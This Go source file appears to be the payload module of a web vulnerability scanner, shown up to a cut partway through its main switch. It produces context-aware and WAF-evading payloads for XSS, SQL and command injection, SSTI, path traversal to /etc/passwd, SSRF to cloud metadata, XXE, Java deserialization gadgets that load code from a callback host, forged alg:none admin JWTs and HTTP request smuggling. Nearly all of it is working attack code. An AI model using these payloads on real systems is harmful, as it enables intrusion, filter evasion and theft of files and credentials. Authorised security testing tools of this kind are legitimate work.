package payload

import (
	"crypto/rand"
	"encoding/base64"
	"encoding/hex"
	"fmt"
	"net/url"
	"sort"
	"strings"
	"unicode/utf16"
)

var nonceGenerator = defaultRandNonce

func defaultRandNonce() string {
	var b [4]byte
	if _, err := rand.Read(b[:]); err == nil {
		return "ax" + hex.EncodeToString(b[:])
	}
	return "ax9k2f01"
}

func resolveNonce(specNonce string) string {
	if n := strings.TrimSpace(specNonce); n != "" {
		return n
	}
	return nonceGenerator()
}

func parseCallbackTarget(raw string) (baseURL, origin, host string) {
	s := strings.TrimSpace(raw)
	if s == "" {
		return "", "", ""
	}
	baseURL = strings.TrimRight(s, "/")
	if u, err := url.Parse(baseURL); err == nil && u.Host != "" {
		scheme := u.Scheme
		if scheme == "" {
			scheme = "https"
		}
		origin = scheme + "://" + u.Host
		host = u.Hostname()
		if host == "" {
			host = u.Host
		}
		return baseURL, origin, host
	}
	trimmed := strings.TrimPrefix(strings.TrimPrefix(baseURL, "https://"), "http://")
	if i := strings.IndexByte(trimmed, '/'); i >= 0 {
		trimmed = trimmed[:i]
	}
	return baseURL, baseURL, trimmed
}

// AdaptiveSpec describes the observed target context and failure/WAF signature used to
// dynamically synthesize non-static evasion & context-breakout payloads.
type AdaptiveSpec struct {
	VulnClass      string   `json:"vuln_class"` // xss|sqli|rce|ssti|traversal|ssrf|xxe|deserialization|auth_bypass|prototype_pollution|crlf
	Context        string   `json:"context"`    // html_text|html_attr|html_attr_dq|html_attr_sq|html_attr_unquoted|js_string|js_string_dq|js_template|uri_attr|sql_int|sql_str|cmd_posix|cmd_win|path|template
	WAFVendor      string   `json:"waf_vendor"` // cloudflare|modsecurity|aws_waf|imperva|akamai|safeline|btwaf|""
	StackHint      string   `json:"stack_hint"` // php|python|node|java|go|dotnet|mysql|postgres|mssql|sqlite|mongo|oracle
	CSPHeader      string   `json:"csp_header"`
	BaseValue      string   `json:"base_value"`
	Nonce          string   `json:"nonce"`
	TargetHost     string   `json:"target_host"`
	CallbackURL       string   `json:"callback_url"`
	SurvivingChars    string   `json:"surviving_chars"`
	SurvivingFramings []string `json:"surviving_framings,omitempty"`
	BlockedTokens     []string `json:"blocked_tokens,omitempty"`
}

func collectSurvivingMetachars(segment string) string {
	var surviving string
	for _, ch := range []string{`"`, `'`, `<`, `>`, "`", `/`, `(`, `)`} {
		if strings.Contains(segment, ch) {
			surviving += ch
		}
	}
	return surviving
}

func inspectTagAttributeContext(tagPart string) (attrName, quoteCtx string) {
	i := 0
	n := len(tagPart)
	if i < n && tagPart[i] == '<' {
		i++
	}
	// Skip tag name
	for i < n && tagPart[i] != ' ' && tagPart[i] != '\t' && tagPart[i] != '\r' && tagPart[i] != '\n' && tagPart[i] != '>' {
		i++
	}
	for i < n {
		// Skip whitespace between attributes
		for i < n && (tagPart[i] == ' ' || tagPart[i] == '\t' || tagPart[i] == '\r' || tagPart[i] == '\n') {
			i++
		}
		if i >= n {
			return "", "html_attr"
		}
		nameStart := i
		for i < n && tagPart[i] != '=' && tagPart[i] != ' ' && tagPart[i] != '\t' && tagPart[i] != '\r' && tagPart[i] != '\n' && tagPart[i] != '"' && tagPart[i] != '\'' {
			i++
		}
		curName := strings.ToLower(tagPart[nameStart:i])
		for i < n && (tagPart[i] == ' ' || tagPart[i] == '\t' || tagPart[i] == '\r' || tagPart[i] == '\n') {
			i++
		}
		if i >= n {
			return curName, "html_attr"
		}
		if tagPart[i] != '=' {
			// Boolean attribute without '='; continue scanning remaining attributes.
			continue
		}
		i++ // consume '='
		for i < n && (tagPart[i] == ' ' || tagPart[i] == '\t' || tagPart[i] == '\r' || tagPart[i] == '\n') {
			i++
		}
		if i >= n {
			return curName, "html_attr_unquoted"
		}
		if tagPart[i] == '"' || tagPart[i] == '\'' {
			q := tagPart[i]
			i++
			closeRel := strings.IndexByte(tagPart[i:], q)
			if closeRel < 0 {
				if q == '"' {
					return curName, "html_attr_dq"
				}
				return curName, "html_attr_sq"
			}
			i += closeRel + 1
			continue
		}
		// Unquoted attribute value: ends at next whitespace
		valStart := i
		for i < n && tagPart[i] != ' ' && tagPart[i] != '\t' && tagPart[i] != '\r' && tagPart[i] != '\n' {
			i++
		}
		_ = valStart
		if i >= n {
			return curName, "html_attr_unquoted"
		}
	}
	return "", "html_attr"
}

// DetectXSSContext classifies where an HTTP reflection canary landed (html_text, html_attr_dq,
// html_attr_sq, html_attr_unquoted, js_string, js_string_dq, js_template, uri_attr, css_style)
// and which metacharacters survived server-side sanitization across the enclosing tag/attribute/script context.
func DetectXSSContext(body, marker string) (ctxType string, surviving string) {
	if marker == "" {
		return "html_text", ""
	}
	idx := strings.Index(body, marker)
	if idx < 0 {
		return "none", ""
	}
	afterStart := idx + len(marker)
	prefix := body[:idx]
	lowPrefix := strings.ToLower(prefix)
	lowAfter := strings.ToLower(body[afterStart:])

	lastScriptOpen := strings.LastIndex(lowPrefix, "<script")
	lastScriptClose := strings.LastIndex(lowPrefix, "</script")
	if lastScriptOpen >= 0 && lastScriptOpen > lastScriptClose {
		if openEnd := strings.IndexByte(prefix[lastScriptOpen:], '>'); openEnd >= 0 {
			scriptBodyPrefix := prefix[lastScriptOpen+openEnd+1:]
			winEnd := len(body)
			if closeRel := strings.Index(lowAfter, "</script"); closeRel >= 0 {
				winEnd = afterStart + closeRel
			} else if winEnd-afterStart > 4096 {
				winEnd = afterStart + 4096
			}
			surviving = collectSurvivingMetachars(body[afterStart:winEnd])
			sq := strings.Count(scriptBodyPrefix, "'") - strings.Count(scriptBodyPrefix, `\'`)
			dq := strings.Count(scriptBodyPrefix, `"`) - strings.Count(scriptBodyPrefix, `\"`)
			bt := strings.Count(scriptBodyPrefix, "`") - strings.Count(scriptBodyPrefix, "\\`")
			switch {
			case bt%2 == 1:
				return "js_template", surviving
			case dq%2 == 1:
				return "js_string_dq", surviving
			case sq%2 == 1:
				return "js_string", surviving
			default:
				return "script_block", surviving
			}
		}
	}

	lastStyleOpen := strings.LastIndex(lowPrefix, "<style")
	lastStyleClose := strings.LastIndex(lowPrefix, "</style")
	if lastStyleOpen >= 0 && lastStyleOpen > lastStyleClose {
		if strings.IndexByte(prefix[lastStyleOpen:], '>') >= 0 {
			winEnd := len(body)
			if closeRel := strings.Index(lowAfter, "</style"); closeRel >= 0 {
				winEnd = afterStart + closeRel
			} else if winEnd-afterStart > 4096 {
				winEnd = afterStart + 4096
			}
			return "css_style", collectSurvivingMetachars(body[afterStart:winEnd])
		}
	}

	lastLT := strings.LastIndexByte(prefix, '<')
	lastGT := strings.LastIndexByte(prefix, '>')
	if lastLT >= 0 && lastLT > lastGT {
		tagPart := prefix[lastLT:]
		winEnd := len(body)
		if gtRel := strings.IndexByte(body[afterStart:], '>'); gtRel >= 0 {
			winEnd = afterStart + gtRel + 1
		} else if winEnd-afterStart > 2048 {
			winEnd = afterStart + 2048
		}
		surviving = collectSurvivingMetachars(body[afterStart:winEnd])
		attrName, quoteCtx := inspectTagAttributeContext(tagPart)
		switch attrName {
		case "style":
			return "css_style", surviving
		case "href", "src", "action", "formaction", "data", "xlink:href", "poster", "background":
			return "uri_attr", surviving
		}
		return quoteCtx, surviving
	}

	winEnd := len(body)
	if closeRel := strings.Index(lowAfter, "</"); closeRel >= 0 {
		endTag := closeRel
		if gtRel := strings.IndexByte(body[afterStart+closeRel:], '>'); gtRel >= 0 {
			endTag = closeRel + gtRel + 1
		}
		winEnd = afterStart + endTag
	} else if winEnd-afterStart > 512 {
		winEnd = afterStart + 512
	}
	return "html_text", collectSurvivingMetachars(body[afterStart:winEnd])
}

// AdaptiveCandidate represents a synthesized probe payload paired with its mutation rationale.
type AdaptiveCandidate struct {
	Payload        string `json:"payload"`
	Technique      string `json:"technique"`
	Context        string `json:"context,omitempty"`
	ConstraintsMet bool   `json:"constraints_met,omitempty"`
}

// SynthesizeAdaptivePayloads dynamically generates context-aware, WAF-adapted, and stack-tuned
// payloads instead of relying on fixed static probe lists.
func SynthesizeAdaptivePayloads(spec AdaptiveSpec) []AdaptiveCandidate {
	cls := strings.ToLower(strings.TrimSpace(spec.VulnClass))
	ctx := strings.ToLower(strings.TrimSpace(spec.Context))
	waf := strings.ToLower(strings.TrimSpace(spec.WAFVendor))
	stack := strings.ToLower(strings.TrimSpace(spec.StackHint))
	nonce := resolveNonce(spec.Nonce)
	cbBase, cbOrigin, cbHost := parseCallbackTarget(spec.CallbackURL)
	base := spec.BaseValue
	if base == "" {
		base = "1"
	}

	var out []AdaptiveCandidate
	seen := map[string]bool{}
	add := func(p, tech, pctx string) {
		if p == "" || seen[p] {
			return
		}
		seen[p] = true
		out = append(out, AdaptiveCandidate{Payload: p, Technique: tech, Context: pctx})
	}

	switch cls {
	case "xss":
		cspDirs := parseCSPDirectives(spec.CSPHeader)
		cspLow := strings.ToLower(spec.CSPHeader)
		scriptSrc := cspDirs["script-src"]
		if scriptSrc == "" {
			scriptSrc = cspDirs["script-src-elem"]
		}
		if scriptSrc == "" {
			scriptSrc = cspDirs["default-src"]
		}
		// Dynamically break out of the observed reflection context first
		switch ctx {
		case "js_string":
			add(fmt.Sprintf(`';alert('%s');//`, nonce), "js_single_quote_breakout", "js_string")
			add(fmt.Sprintf(`'-alert('%s')-'`, nonce), "js_single_quote_arith_breakout", "js_string")
			add(fmt.Sprintf(`</script><script>alert('%s')</script>`, nonce), "script_tag_close_breakout", "js_string")
			add(fmt.Sprintf(`\u0027-alert('%s')-\u0027`, nonce), "unicode_escaped_js_expr", "js_string")
		case "js_string_dq":
			add(fmt.Sprintf(`";alert("%s");//`, nonce), "js_double_quote_breakout", "js_string_dq")
			add(fmt.Sprintf(`"-alert("%s")-"`, nonce), "js_double_quote_arith_breakout", "js_string_dq")
			add(fmt.Sprintf(`</script><img src=x onerror=alert('%s')>`, nonce), "script_close_img_onerror", "js_string_dq")
			add(fmt.Sprintf(`\u0022-alert('%s')-\u0022`, nonce), "unicode_escaped_dq_expr", "js_string_dq")
		case "js_template":
			add(fmt.Sprintf(`${alert('%s')}`, nonce), "template_literal_interp", "js_template")
			add("`+alert('"+nonce+"')+`", "template_literal_backtick_break", "js_template")
		case "script_block":
			add(fmt.Sprintf(`alert('%s');//`, nonce), "raw_script_block_exec", "script_block")
			add(fmt.Sprintf(`(0,eval)("al"+"ert('%s')")`, nonce), "eval_concat_script_block", "script_block")
		case "html_attr", "html_attr_dq", "html_attr_sq", "html_attr_unquoted":
			if ctx != "html_attr_sq" {
				add(fmt.Sprintf(`" onfocus=alert('%s') autofocus="`, nonce), "attr_double_quote_event", ctx)
				add(fmt.Sprintf(`"style="animation-name:x" onanimationstart=alert('%s') "`, nonce), "attr_css_animation_event", ctx)
			}
			if ctx != "html_attr_dq" {
				add(fmt.Sprintf(`' onmouseover=alert('%s') autofocus='`, nonce), "attr_single_quote_event", ctx)
			}
			if ctx == "html_attr_unquoted" {
				add(fmt.Sprintf(` x onfocus=alert('%s') autofocus`, nonce), "attr_unquoted_space_event", ctx)
			}
			add(fmt.Sprintf(`"><svg/onload=alert('%s')>`, nonce), "attr_tag_close_svg", ctx)
			add(fmt.Sprintf(`"><details open ontoggle=top['con'+'firm']('%s')>`, nonce), "attr_tag_close_details_ontoggle", ctx)
			b64Doc := base64.StdEncoding.EncodeToString([]byte(fmt.Sprintf("document.title=%q", nonce)))
			add(fmt.Sprintf(`"><input autofocus onfocus=window['eval'](atob('%s')) data-n="%s">`, b64Doc, nonce), "attr_tag_close_input_onfocus", ctx)
			add(fmt.Sprintf(`"><svg><animate onbegin=top['ev'+'al']('document.title="%s"') attributeName=x dur=1s>`, nonce), "attr_tag_close_svg_animate_onbegin", ctx)
		case "css_style":
			add(fmt.Sprintf(`");}</style><details open ontoggle=confirm('%s')>`, nonce), "css_style_tag_escape_ontoggle", ctx)
			add(fmt.Sprintf(`"><details open ontoggle=document.title='%s'>`, nonce), "style_attr_close_details_ontoggle", ctx)
			add(fmt.Sprintf(`" oncontentvisibilityautostatechange="document.title='%s'" style="content-visibility:auto;`, nonce), "style_attr_content_visibility_event", ctx)
		case "uri_attr":
			add(fmt.Sprintf(`javascript:alert('%s')//`, nonce), "javascript_uri", "uri_attr")
			add(fmt.Sprintf(`java%%09script:alert('%s')`, nonce), "tab_obfuscated_js_uri", "uri_attr")
			add(fmt.Sprintf(`&#x6a;&#x61;&#x76;&#x61;&#x73;&#x63;&#x72;&#x69;&#x70;&#x74;:alert('%s')`, nonce), "html_entity_js_uri", "uri_attr")
			add(fmt.Sprintf(`data:text/html,<script>alert('%s')</script>`, nonce), "data_uri_html_script", "uri_attr")
		default:
			add(fmt.Sprintf(`<svg/onload=alert('%s')>`, nonce), "svg_onload", "html_text")
			add(fmt.Sprintf(`<details/open/ontoggle=alert('%s')>`, nonce), "details_ontoggle", "html_text")
			add(fmt.Sprintf(`<img src=x onerror=alert('%s')>`, nonce), "img_onerror", "html_text")
			add(fmt.Sprintf(`<math><mtext><table><mglyph><style><!--</style><img src=x onerror=alert('%s')>`, nonce), "mutation_xss_namespace", "html_text")
		}
		if waf != "" || cspLow != "" {
			// WAF/CSP differential mutations: DOM clobbering, base-uri, eventless tags, non-onload/onerror triggers
			add(fmt.Sprintf(`"><details open ontoggle=top['al'+'ert']('%s')>`, nonce), "waf_details_ontoggle", ctx)
			add(fmt.Sprintf(`"><input autofocus onfocus=top['con'+'firm']('%s')>`, nonce), "waf_input_autofocus_onfocus", ctx)
			add(fmt.Sprintf(`"><svg><animate onbegin=top['con'+'firm']('%s') attributeName=x dur=1s>`, nonce), "waf_svg_animate_onbegin", ctx)
			add(fmt.Sprintf(`"><div style="content-visibility:auto" oncontentvisibilityautostatechange=document.title='%s'>`, nonce), "waf_content_visibility_event", ctx)
			add(fmt.Sprintf(`<svg/onload=top['al'+'ert']('%s')>`, nonce), "waf_bracket_string_concat", ctx)
			add(fmt.Sprintf(`<img/src=1/onerror=(confirm)('%s')>`, nonce), "waf_slash_attr_confirm", ctx)
			add(fmt.Sprintf(`<a id=defaultAvatar href="javascript:alert('%s')">x</a>`, nonce), "dom_clobber_anchor", ctx)
			add(fmt.Sprintf(`<iframe srcdoc="<script>parent.postMessage('%s','*')</script>">`, nonce), "iframe_srcdoc_postmessage", ctx)
			if _, hasBase := cspDirs["base-uri"]; !hasBase && (strings.Contains(scriptSrc, "strict-dynamic") || strings.Contains(scriptSrc, "nonce-")) {
				baseHref := "https://example.invalid/" + nonce + "/"
				if cbBase != "" {
					baseHref = cbBase + "/" + nonce + "/"
				}
				add(`<base href="`+baseHref+`">`, "csp_missing_base_uri_dangling", ctx)
			}
			if strings.Contains(scriptSrc, "unsafe-eval") || strings.Contains(scriptSrc, "ajax.googleapis") || strings.Contains(scriptSrc, "cdnjs") || strings.Contains(scriptSrc, "jsdelivr") || strings.Contains(scriptSrc, "unpkg") {
				add(`<script src="https://ajax.googleapis.com/ajax/libs/angularjs/1.8.2/angular.min.js"></script><div ng-app ng-csp>{{$eval.constructor("alert('`+nonce+`')")()}}</div>`, "csp_angularjs_cdn_gadget", ctx)
			}
			if objSrc, hasObj := cspDirs["object-src"]; !hasObj || (!strings.Contains(objSrc, "'none'") && scriptSrc != "") {
				add(`<object data="data:text/html,<script>alert('`+nonce+`')</script>"></object>`, "csp_missing_object_src_none", ctx)
			}
			if strings.Contains(scriptSrc, "data:") {
				add(`<script src="data:text/javascript,alert('`+nonce+`')"></script>`, "csp_data_scheme_script", ctx)
			}
		}

	case "sqli":
		quote := "'"
		if ctx == "sql_int" {
			quote = ""
		}
		if waf == "cloudflare" || waf == "modsecurity" || waf == "safeline" || waf == "aws_waf" || waf == "generic" || waf != "" {
			add(base+quote+`/*!50000OR*/1=1#`, "mysql_versioned_comment_waf_bypass", ctx)
			add(base+quote+`%0aOR%0a1=1--%20`, "newline_whitespace_waf_bypass", ctx)
			add(base+quote+` OR/**/'`+nonce+`'='`+nonce+`-- `, "inline_comment_boolean", ctx)
			add(base+quote+`||1=1-- `, "logical_pipe_or", ctx)
		} else {
			add(base+quote+` AND 1=1-- `, "boolean_true_probe", ctx)
			add(base+quote+` AND 1=2-- `, "boolean_false_probe", ctx)
		}
		switch {
		case strings.Contains(stack, "postgres"):
			add(base+quote+`;SELECT pg_sleep(5)-- `, "postgres_stacked_sleep", ctx)
			add(base+quote+` AND 1=CAST(CHR(97)||CHR(120) AS INT)-- `, "postgres_cast_error", ctx)
		case strings.Contains(stack, "mssql"):
			add(base+quote+`;WAITFOR DELAY '0:0:5'-- `, "mssql_waitfor_sleep", ctx)
		case strings.Contains(stack, "sqlite"):
			add(base+quote+` AND 1=LIKE('ABCDEFG',UPPER(HEX(RANDOMBLOB(500000000/2))))-- `, "sqlite_heavy_blob_delay", ctx)
		case strings.Contains(stack, "mongo"):
			add(`{"$ne":null}`, "mongo_ne_type_confusion", "json")
			add(`{"$regex":"^.*"}`, "mongo_regex_extract", "json")
		default:
			add(base+quote+` AND (SELECT 1 FROM (SELECT COUNT(*),CONCAT('`+nonce+`',FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)-- `, "mysql_floor_rand_error", ctx)
		}

	case "rce":
		if strings.Contains(ctx, "win") || strings.Contains(stack, "win") || strings.Contains(stack, "dotnet") {
			add(`&echo `+nonce, "cmd_amp_echo", "cmd_win")
			add(`|set /a 1337+7331`, "cmd_arith_probe", "cmd_win")
			psCmd := "Write-Output '" + nonce + "'"
			u16 := utf16.Encode([]rune(psCmd))
			rawBytes := make([]byte, 0, len(u16)*2)
			for _, w := range u16 {
				rawBytes = append(rawBytes, byte(w), byte(w>>8))
			}
			add(`;powershell -Enc `+base64.StdEncoding.EncodeToString(rawBytes), "powershell_enc", "cmd_win")
		} else {
			add(`;printf '`+nonce+`'`, "posix_printf", "cmd_posix")
			add(`$(printf '`+nonce+`')`, "posix_cmdsubst", "cmd_posix")
			if waf != "" {
				// $IFS$9 / quote splitting / wildcard binary evasion
				add(`;p'r'intf$IFS'`+nonce+`'`, "waf_ifs_quote_split_rce", "cmd_posix")
				add("\n/bin/sh -c 'echo "+nonce+"'", "newline_subshell_rce", "cmd_posix")
				add(`;/???/bin/echo`+"${IFS}"+nonce, "glob_path_rce", "cmd_posix")
			}
		}

	case "ssti":
		// Compute dynamic non-collision integer arithmetic from nonce bytes
		a, b := deriveArithmeticFactors(nonce)
		expr := fmt.Sprintf("%d*%d", a, b)
		add("{{"+expr+"}}", "jinja_twig_ssti", "template")
		add("${"+expr+"}", "el_freemarker_ssti", "template")
		add("<%= "+expr+" %>", "erb_ejs_ssti", "template")
		add("#{"+expr+"}", "ruby_pebble_ssti", "template")
		add("*{"+expr+"}", "thymeleaf_ssti", "template")
		if strings.Contains(stack, "python") || strings.Contains(stack, "jinja") {
			add(`{{cycler.__init__.__globals__.os.popen('echo `+nonce+`').read()}}`, "jinja2_cycler_rce", "template")
		}

	case "traversal":
		add("../../../../../../../etc/passwd", "dotdot_unix_passwd", "path")
		add("..%2f..%2f..%2f..%2fetc%2fpasswd", "single_urlencoded_traversal", "path")
		add("..%252f..%252f..%252f..%252fetc%252fpasswd", "double_urlencoded_traversal", "path")
		add("..;/..;/..;/..;/etc/passwd", "spring_tomcat_semicolon_traversal", "path")
		add("....//....//....//....//etc/passwd", "non_recursive_strip_bypass", "path")
		add("..%c0%af..%c0%af..%c0%afetc/passwd", "overlong_utf8_slash", "path")
		add(`..\..\..\..\windows\win.ini`, "windows_backslash_ini", "path")
		if strings.Contains(stack, "php") {
			add("php://filter/convert.base64-encode/resource=/etc/passwd", "php_filter_b64", "path")
		}
	case "ssrf":
		cb := strings.TrimRight(spec.CallbackURL, "/")
		if cb == "" {
			cb = "http://169.254.169.254"
		}
		trusted := spec.TargetHost
		if trusted == "" {
			trusted = "trusted.local"
		}
		cbHost := strings.TrimPrefix(strings.TrimPrefix(cb, "https://"), "http://")
		add(cb+"/"+nonce, "direct_callback_or_imds", "url")
		add("http://"+trusted+"@"+cbHost+"/"+nonce, "userinfo_at_parser_diff", "url")
		add(cb+"#@"+trusted+"/"+nonce, "fragment_at_parser_diff", "url")
		add(cb+`\.\`+trusted+"/"+nonce, "backslash_authority_diff", "url")
		add("http://0xa9fea9fe/latest/meta-data/", "hex_ip_imds", "url")
		add("http://0251.0376.0251.0376/latest/meta-data/", "octal_ip_imds", "url")
		add("http://[::ffff:169.254.169.254]/latest/meta-data/", "ipv6_mapped_imds", "url")
		add("http://127.1:80/"+nonce, "short_loopback_ip", "url")
	case "deserialization":
		oob := cbBase
		if oob == "" {
			oob = "http://127.0.0.1:9/" + nonce
		}
		autoTypeHost := nonce + ".invalid"
		if cbHost != "" {
			autoTypeHost = nonce + "." + cbHost
		}
		add(`{"@type":"java.net.Inet4Address","val":"`+autoTypeHost+`"}`, "fastjson_autotype_probe", "json")
		add(`{"@type":"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"`+oob+`","autoCommit":true}`, "fastjson_jndi_oob", "json")
		add(`["org.springframework.context.support.ClassPathXmlApplicationContext","`+oob+`/spring.xml"]`, "jackson_enable_default_typing", "json")
		add(`!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["`+oob+`"]]]]`, "snakeyaml_urlclassloader", "yaml")
		add(`O:8:"stdClass":1:{s:5:"artex";s:8:"`+nonce+`";}`, "php_unserialize_probe", "raw")
	case "xxe":
		oob := spec.CallbackURL
		if oob == "" && spec.TargetHost != "" {
			oob = "http://" + spec.TargetHost + "/" + nonce
		}
		if oob == "" {
			oob = "http://127.0.0.1:9/" + nonce
		}
		add(`<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE artex [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><root><v>&xxe;</v></root>`, "xxe_file_passwd", "xml")
		add(`<?xml version="1.0"?><!DOCTYPE a [<!ENTITY % e SYSTEM "`+oob+`">%e;]><a/>`, "xxe_oob_param_entity", "xml")
		add(`<root xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include parse="text" href="file:///etc/passwd"/></root>`, "xxe_xinclude_passwd", "xml")
	case "prototype_pollution":
		add("__proto__[artexPp"+nonce+"]=polluted_"+nonce, "query_proto_bracket", "query")
		add("__proto__.artexPp"+nonce+"=polluted_"+nonce, "query_proto_dot", "query")
		add("constructor[prototype][artexPp"+nonce+"]=polluted_"+nonce, "query_constructor_proto", "query")
		add("constructor.prototype.artexPp"+nonce+"=polluted_"+nonce, "query_constructor_dot", "query")
		add("a[__proto__][artexPp"+nonce+"]=polluted_"+nonce, "query_nested_proto_bracket", "query")
		add("%5f%5fproto%5f%5f%5BartexPp"+nonce+"%5D=polluted_"+nonce, "encoded_proto_bracket", "query")
		add(`{"__proto__":{"artexPp`+nonce+`":"polluted_`+nonce+`"}}`, "json_proto_merge", "json")
		add(`{"constructor":{"prototype":{"artexPp`+nonce+`":"polluted_`+nonce+`"}}}`, "json_constructor_proto_merge", "json")
		add(`{"a":{"__proto__":{"artexPp`+nonce+`":"polluted_`+nonce+`"}}}`, "json_nested_proto_merge", "json")
	case "crlf":
		add("1%0d%0aX-Artex-CRLF: "+nonce, "crlf_encoded", "header")
		add("1%0aX-Artex-CRLF: "+nonce, "lf_encoded", "header")
		add("1%E5%98%8A%E5%98%8DX-Artex-CRLF: "+nonce, "utf8_overlong_crlf", "header")
	case "auth_bypass", "auth":
		add("admin", "param_role_tamper", ctx)
		add(`{"role":"admin","is_admin":true}`, "json_role_escalation", "json")
		add("/admin;."+nonce, "semicolon_path_bypass", "path")
		add("X-Original-URL: /admin", "header_original_url_bypass", "header")
		add("X-Forwarded-For: 127.0.0.1", "header_xff_bypass", "header")
	case "redirect", "open_redirect":
		host := strings.TrimSpace(spec.TargetHost)
		if host == "" {
			host = "trusted.local"
		}
		redirHost := "callback.invalid"
		if cbHost != "" {
			redirHost = cbHost
		}
		add("https://"+redirHost+"/"+nonce, "external_https_redirect", "url")
		add("//"+redirHost+"/"+nonce, "protocol_relative_redirect", "url")
		add("https://"+host+"@"+redirHost+"/"+nonce, "userinfo_at_redirect", "url")
		add("https://"+redirHost+"\\@"+host+"/"+nonce, "backslash_authority_redirect", "url")
		add(`/\`+redirHost+`/`+nonce, "slash_backslash_redirect", "url")
	case "cors":
		host := strings.TrimSpace(spec.TargetHost)
		if host == "" {
			host = "example.com"
		}
		corsOrigin := "https://callback.invalid"
		if cbOrigin != "" {
			corsOrigin = cbOrigin
		}
		suffixHost := host + ".invalid"
		if cbHost != "" {
			suffixHost = host + "." + cbHost
		}
		add(corsOrigin, "arbitrary_origin", "header")
		add("null", "null_origin", "header")
		add("https://"+suffixHost, "prefix_suffix_origin", "header")
		add("https://sub"+host, "unanchored_suffix_origin", "header")
	case "graphql":
		add(`{"query":"{__schema{queryType{name} types{name fields{name}}}}"}`, "graphql_introspection", "graphql")
		add(`{"query":"query{a1:__typename a2:__typename a3:__typename}"}`, "graphql_alias_batch_probe", "graphql")
		add(`[{"query":"{__typename}"},{"query":"{__schema{queryType{name}}}"}]`, "graphql_json_array_batch", "graphql")
		add(`{"query":"query{...F} fragment F on Query{__schema{types{name}}}"}`, "graphql_fragment_introspection", "graphql")
		add("{\"query\":\"{\\n__schema\\n{\\ntypes{name}\\n}}\"}", "graphql_newline_introspection", "graphql")
		add(`{"query":"{__schema{directives{name locations}}}"}`, "graphql_directives_introspection", "graphql")
		add(`{"query":"{__type(name:\"User\"){name fields{name}}}"}`, "graphql_type_suggestion_probe", "graphql")
	case "jwt":
		noneHdr := base64.RawURLEncoding.EncodeToString([]byte(`{"alg":"none","typ":"JWT"}`))
		noneCapHdr := base64.RawURLEncoding.EncodeToString([]byte(`{"alg":"None","typ":"JWT"}`))
		noneBody := base64.RawURLEncoding.EncodeToString([]byte(fmt.Sprintf(`{"sub":"admin","role":"admin","nonce":%q}`, nonce)))
		add(noneHdr+"."+noneBody+".", "jwt_alg_none_admin", "jwt")
		add(noneCapHdr+"."+noneBody+".", "jwt_alg_none_case_admin", "jwt")
		kidTravHdr := base64.RawURLEncoding.EncodeToString([]byte(`{"alg":"HS256","kid":"../../../../dev/null","typ":"JWT"}`))
		add(kidTravHdr+"."+noneBody+".", "jwt_kid_dev_null_token", "jwt")
		add(`{"alg":"HS256","kid":"../../../../dev/null","typ":"JWT"}`, "jwt_kid_dev_null_header", "jwt")
		kidSQLiJSON := fmt.Sprintf(`{"alg":"HS256","kid":"' UNION SELECT '%s'--","typ":"JWT"}`, nonce)
		add(base64.RawURLEncoding.EncodeToString([]byte(kidSQLiJSON))+"."+noneBody+".", "jwt_kid_sqli_token", "jwt")
		add(kidSQLiJSON, "jwt_kid_sqli_header", "jwt")
		jwkHdrJSON := fmt.Sprintf(`{"alg":"RS256","typ":"JWT","jwk":{"kty":"RSA","kid":"%s","n":"sXch3q9","e":"AQAB"}}`, nonce)
		add(base64.RawURLEncoding.EncodeToString([]byte(jwkHdrJSON))+"."+noneBody+".sig", "jwt_jwk_embedded_token", "jwt")
		if cbBase != "" {
			jkuHdrJSON := fmt.Sprintf(`{"alg":"RS256","typ":"JWT","jku":"%s/.well-known/jwks.json"}`, cbBase)
			add(base64.RawURLEncoding.EncodeToString([]byte(jkuHdrJSON))+"."+noneBody+".sig", "jwt_jku_oast_token", "jwt")
		}
	case "grpc", "websocket":
		wsOrigin := "https://evil.example"
		if cbOrigin != "" {
			wsOrigin = cbOrigin
		}
		add(`{"Origin":"`+wsOrigin+`","upgrade":"websocket"}`, "cswsh_arbitrary_origin", "ws")
		add(`{"grpc-metadata-x-user-id":"admin","grpc-metadata-x-role":"admin"}`, "grpc_gateway_identity_header", "grpc")
	case "smuggling", "http_smuggling":
		smuggleHost := strings.TrimSpace(spec.TargetHost)
		if smuggleHost == "" {
			smuggleHost = "target.local"
		}
		add("POST / HTTP/1.1\r\nHost: "+smuggleHost+"\r\nContent-Length: 4\r\nTransfer-Encoding: chunked\r\n\r\n1\r\nZ\r\nQ", "cl_te_desync_probe", "raw_http")
		add("POST / HTTP/1.1\r\nHost: "+smuggleHost+"\r\nContent-Length: 6\r\nTransfer-Encoding: chunked\r\n\r\n0\r\n\r\nG", "te_cl_desync_probe", "raw_http")
		add("POST / HTTP/1.1\r\nHost: "+smuggleHost+"\r\nContent-Length: 4\r\nTransfer-Encoding: xchunked\r\nTransfer-Encoding: chunked\r\n\r\n1\r\nZ\r\n0\r\n\r\n", "te_te_obfuscated_probe", "raw_http")
		add(fmt.Sprintf(`{"protocol":"h2","variant":"H2.CL","headers":{":method":"POST",":path":"/","content-length":"0"},"body":"GET /admin_%s HTTP/1.1\r\nHost: %s\r\n\r\n"}`, nonce, smuggleHost), "h2_cl_desync_probe", "http2")
		add(fmt.Sprintf(`{"protocol":"h2","variant":"H2.TE","headers":{":method":"POST",":path":"/","transfer-encoding":"chunked"},"body":"0\r\n\r\nGET /%s HTTP/1.1\r\nHost: %s\r\n\r\n"}`, nonce, smuggleHost), "h2_te_desync_probe", "http2")
		add("GET / HTTP/1.1\r\nHost: "+smuggleHost+"\r\nConnection: Upgrade, HTTP2-Settings\r\nUpgrade: h2c\r\nHTTP2-Settings: AAMAAABkAARAAAAAAAIAAAAA\r\n\r\n", "h2c_upgrade_smuggle_probe", "raw_http")
	case "race_condition", "concurrency", "race":
		raceHost := strings.TrimSpace(spec.TargetHost)
		if raceHost == "" {
			raceHost = "target.local"
		}
		add(fmt.Sprintf(`{"mode":"h2_single_packet_sync","concurrency":20,"host":%q,"nonce":%q,"expect":"at_most_once"}`, raceHost, nonce), "race_h2_single_packet_burst", "concurrency")
		add(fmt.Sprintf(`{"mode":"h1_last_byte_sync","concurrency":16,"host":%q,"nonce":%q,"barrier":"final_crlf"}`, raceHost, nonce), "race_h1_last_byte_sync", "concurrency")
